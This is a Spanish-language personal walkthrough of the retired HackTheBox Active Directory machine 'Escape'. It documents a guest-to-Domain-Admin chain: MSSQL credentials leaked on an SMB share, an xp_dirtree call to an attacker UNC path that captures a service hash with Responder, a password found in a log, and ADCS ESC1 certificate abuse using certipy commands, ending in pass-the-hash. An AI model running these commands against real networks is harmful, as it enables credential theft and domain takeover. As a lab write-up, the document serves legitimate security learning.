---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Escape"
formato: máquina
leido: 
aliases:
  - HTB Escape
  - Escape
tags:
  - dominio/ad
  - plataforma/windows
---

# @htb-escape

## De qué va

Máquina **Escape** de HackTheBox (Windows, AD, Media, retirada). Cadena **guest → Domain Admin**: SMB anónimo filtra credenciales de MSSQL en un PDF, fuerzo al servicio SQL a autenticarse contra mí (**`xp_dirtree`**) para robar su hash, un log deja otra credencial, y el privesc es **ADCS ESC1**.

## Cadena en una línea

`nmap` (DC + **MSSQL 1433**, dominio `sequel.htb`) → SMB como **guest** → share `Public` tiene un PDF con `PublicUser:GuestUserCantWrite1` → `impacket-mssqlclient` → **`xp_dirtree`** a una UNC mía → **Responder** captura el NTLMv2 de `sql_svc` → `john` (`REGGIE1234ronnie`) → **WinRM** → `ERRORLOG.bak` filtra la pass de `ryan.cooper` (`NuclearMosquito3`) → `Certify find /vulnerable` → plantilla **`UserAuthentication` (ESC1)** → `certipy req` con `-upn administrator` → `certipy auth` saca el **hash NTLM del admin** → **Pass-the-Hash**.

## Reconocimiento

> **Técnica:** [[MOC - AD enumeración]] · [[SMB - sesión nula e IPC$]] · [[SMB - matriz de referencia]]
>
> 1. `nmap -p- -sCV` → maraña de puertos de DC + **1433 (MSSQL)**. Hosts `sequel.htb` y `dc.sequel.htb` → `/etc/hosts`. Diferencia horaria de 8 h: anotada para Kerberos.
> 2. `smbclient -L` como **guest** → share `Public`; dentro, `SQL Server Procedures.pdf` con creds de MSSQL `PublicUser:GuestUserCantWrite1`.

^recon

## Foothold — xp_dirtree → hash de sql_svc

> **Técnica:** [[MSSQL - matriz de referencia]] · [[Envenenamiento de resolución de nombres]] (Responder) · [[Cracking offline - matriz de referencia]] · [[WinRM - matriz de referencia]]
>
> 1. `impacket-mssqlclient PublicUser:GuestUserCantWrite1@sequel.htb`. La base no tiene nada jugoso, pero puedo **forzar autenticación**: `xp_dirtree` sobre una ruta UNC hace que el server (cuenta `sql_svc`) conecte a mi SMB.
>    ```sql
>    EXEC xp_dirtree '\\10.10.14.x\test'
>    ```
> 2. **Responder** captura el NTLMv2 de `sql_svc` → `john` → `REGGIE1234ronnie`.
> 3. **Confirma:** `evil-winrm -i sequel.htb -u sql_svc -p REGGIE1234ronnie`.

^foothold

## Lateral — credencial en el log

> **Técnica:** [[Búsqueda de credenciales en Linux - matriz de referencia]] (secretos en logs, idea transferible a Windows)
>
> 1. En `C:\sqlserver\Logs\ERRORLOG.bak` hay un login fallido de `ryan.cooper` con la pass en claro: `NuclearMosquito3` (tecleó la pass en el campo de usuario).
> 2. **Confirma:** `evil-winrm -u ryan.cooper -p NuclearMosquito3`; `user.txt`.

^lateral

## Root — ADCS ESC1

> **Técnica:** [[MOC - ADCS]] · [[ADCS - certificado con SAN arbitrario]] · [[ADCS - matriz de referencia]] · [[Kerberos - el flujo de tickets]] · [[Pass-the-hash]]
>
> 1. `Certify.exe cas` confirma la CA `sequel-dc-ca`; `Certify.exe find /vulnerable` → plantilla **`UserAuthentication`** con `ENROLLEE_SUPPLIES_SUBJECT` + inscripción para `Authenticated Users` = **ESC1**.
> 2. Pido un cert a nombre del admin (SAN arbitrario) con `ryan.cooper`:
>    ```bash
>    certipy-ad req -u ryan.cooper@sequel.htb -p 'NuclearMosquito3' -upn administrator@sequel.htb \
>      -target sequel.htb -ca sequel-dc-ca -template UserAuthentication -dc-ip <IP>
>    ```
> 3. Sincronizo el reloj (`ntpdate -u dc.sequel.htb`) y autentico con el `.pfx` vía PKINIT para sacar el **hash NTLM del admin**: `certipy auth -pfx administrator.pfx -dc-ip <IP>`.
> 4. **Confirma:** `evil-winrm -u administrator -H <hash>` (Pass-the-Hash); `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[MSSQL - matriz de referencia]] · [[ADCS - certificado con SAN arbitrario]] · [[ADCS - matriz de referencia]] · [[Pass-the-hash]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-escape`)
- [ ] Candidato a fila de matriz (`[[MSSQL - matriz de referencia]]`): **`xp_dirtree` / `xp_subdirs` como coerción de autenticación** del servicio SQL — paso fijo cuando se tiene acceso MSSQL sin ser `sa`.

## Notas

Escape es el caso de libro de **ADCS ESC1**: una plantilla con `ENROLLEE_SUPPLIES_SUBJECT` + inscripción abierta = cualquier usuario pide un cert "como el admin". El resto es credential chaining clásico (PDF en un share, hash del servicio por `xp_dirtree`, pass en un log). El `xp_dirtree` es la técnica transferible de MSSQL: convierte acceso de BBDD en robo de hash de la cuenta de servicio.
